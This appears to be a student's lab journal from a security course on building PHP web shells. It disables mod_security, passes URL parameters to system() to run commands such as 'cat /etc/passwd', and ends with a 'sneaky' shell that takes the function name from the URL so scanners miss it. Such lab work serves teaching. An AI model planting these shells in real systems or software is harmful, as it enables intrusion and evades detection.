# Pre-Lab Setup
If mod_security was enabled/installed before this lab, make sure to disable it before proceeding. 

![image](https://github.com/savannahc502/SavC-TechJournal-SEC260/assets/113316987/6b8a59bb-ee1d-4a61-a340-c8db10f6cc39)
* * Go to `/etc/httpd/conf.d` and comment out the above lines in `mod_security.conf`
* `sudo systemctl restart httpd` 

The test XSS attack via URL should now work: 

![image](https://github.com/savannahc502/SavC-TechJournal-SEC260/assets/113316987/ab7e8854-29aa-4ad7-b30c-6da8bf61483b)

***
# Installing PHP
```
yum install php php-common php-cli php-curl
php -v
systemctl restart httpd
```

Create a basic php file and access it from the web browser (changing index.html to index.php via the `mv` command): 

![image](https://github.com/savannahc502/SavC-TechJournal-SEC260/assets/113316987/b4daee56-5de1-451a-84e7-d0313a7750ef)

![image](https://github.com/savannahc502/SavC-TechJournal-SEC260/assets/113316987/f973e980-715e-4f05-a22f-4723314e8848)

***
# Intro to the PHP Shell
We previously practiced using GET parameters with PHP in [this lab](https://github.com/savannahc502/SavC-TechJournal-SEC260/wiki/GET-%26-POST-Capture-Lab). In PHP, system() function will run system commands within the ( ) e.g.

![image](https://github.com/savannahc502/SavC-TechJournal-SEC260/assets/113316987/caf99324-c95d-4452-922c-53fccb2fa402)
* URL Breakdown: 
  -  I am sending a request to the web server at IP address 10.0.17.103, specifically asking for the "form1.php" file with the query parameter "cmm" set to "whoami". 
    - Everything following the `?` is the query string of the URL
    - "cmm" is the `parameter`, and "whoami" is the `value` of the parameter. These get passed to the script I wrote, and thus the phrase "whoami" is echoed 

***
![image](https://github.com/savannahc502/SavC-TechJournal-SEC260/assets/113316987/153a87a2-08df-485d-b491-5064187dc185)
* Here I changed the `echo` command in my script to the `system` command, thus resulting in `apache` instead of `whoami`

***
# PHP Shell Vulnerabilities 
Create a PHP file and see if you can execute "cat /etc/passwd" through your php file. Remember - you can't send "spaces" through a URL, so need to use %encoding. Then, try other commands. 
* `%20` = space in URL %encoding > [URL Encoding W3 Schools Documentation](https://www.w3schools.com/tags/ref_urlencode.ASP#:~:text=URL%20encoding%20replaces%20unsafe%20ASCII,(%2B)%20sign%20or%20with%20%20)

![image](https://github.com/savannahc502/SavC-TechJournal-SEC260/assets/113316987/23431f9b-c365-4be5-8bb3-3b34dc73f473)
```
<?php

$command1 = $_GET["cmm"];
$output = system($command1); 
echo($output); 

?>
```
* New test file for the next vulnerabilities 

***
## Testing Commands 

![image](https://github.com/savannahc502/SavC-TechJournal-SEC260/assets/113316987/9e82dcb2-5898-4457-8c4e-92555692ee6f)
* Notice that the `%20` between `cat` and `/etc/passwd` in the URL disappears after the page loads 

![image](https://github.com/savannahc502/SavC-TechJournal-SEC260/assets/113316987/e2710a12-294b-4e46-bc2e-03ef4ea360b6)

![image](https://github.com/savannahc502/SavC-TechJournal-SEC260/assets/113316987/ff31daa6-0ed8-45bd-a912-e64581588672)

![image](https://github.com/savannahc502/SavC-TechJournal-SEC260/assets/113316987/12d4b577-bd6a-48bc-9f9d-cb1f29e45c5c)

![image](https://github.com/savannahc502/SavC-TechJournal-SEC260/assets/113316987/df4c462c-92bd-46d7-8d75-0667441e53b1)

***
# PHP Shell by Sending the Function as Parameter

Scanning tools may look for php files with common functions like system() and exec(). However, it is possible to use GET and POST parameters to send the php functions as well as the system commands. 
* Goal: Create a web shell that only has the letters GET in the script.

![image](https://github.com/savannahc502/SavC-TechJournal-SEC260/assets/113316987/e81257d0-93f0-43d3-8570-3c90aedd063c)
* Here, I am collecting the php function of system and the command as values in the URL, and the php script uses the parameters those values are assigned to to actually execute the script. Therefore while the system() function is not in the actual PHP script, the output is the same. 
* Use `&` to join multiple GET parameters 

```
<?PHP
echo("This is Savannah's Sneaky Script "); 

$command1 = $_GET["cmm"];
$command2 = $_GET["system"]; 
$command2($command1); 

?>
```